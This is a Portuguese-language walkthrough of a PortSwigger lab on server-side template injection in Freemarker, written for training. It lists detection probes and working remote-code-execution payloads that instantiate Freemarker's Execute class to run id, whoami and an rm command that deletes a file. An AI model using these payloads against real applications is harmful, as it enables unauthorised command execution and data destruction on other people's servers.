# Lab 03 — Server-side template injection using documentation

**Nível:** Practitioner
**URL:** https://portswigger.net/web-security/server-side-template-injection/exploiting/lab-server-side-template-injection-using-documentation
**Categoria:** SSTI

## Objetivo
Identificar o engine como Freemarker (Java) usando erros e documentação, depois executar RCE para deletar `/home/carlos/morale.txt`.

## Vulnerabilidade
A aplicação usa Freemarker como motor de template e o input do usuário é concatenado diretamente no template. O Freemarker permite instanciar classes Java via `?new()`, incluindo a classe `Execute` que executa comandos do sistema.

## Passos para resolver
1. Testar `${7*7}` — se retornar `49`, é Freemarker ou Velocity.
2. Testar `${badvar}` — o erro menciona "FreeMarker" explicitamente no stack trace.
3. Consultar a documentação do Freemarker para encontrar a classe `Execute`.
4. Executar o payload final.

## Payload

**Detecção:**
```
${7*7}
```

**Confirmação do engine:**
```
${badvar}
```
O erro menciona "FreeMarker" explicitamente no stack trace.

**Payload RCE:**
```
${"freemarker.template.utility.Execute"?new()("id")}
```

**Payload final para deletar arquivo:**
```
${"freemarker.template.utility.Execute"?new()("rm /home/carlos/morale.txt")}
```

**Alternativa com `#assign`:**
```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("whoami")}
```

## Por que funciona
`?new()` é um operador do Freemarker que instancia classes Java pelo nome completo (fully qualified class name). `freemarker.template.utility.Execute` é uma classe incluída no próprio Freemarker, projetada para executar comandos externos — originalmente para uso em desenvolvimento. Quando instanciada, o objeto resultante é chamado como função com o comando desejado. Isso resulta em execução de código no sistema operacional com os privilégios do processo do servidor web.
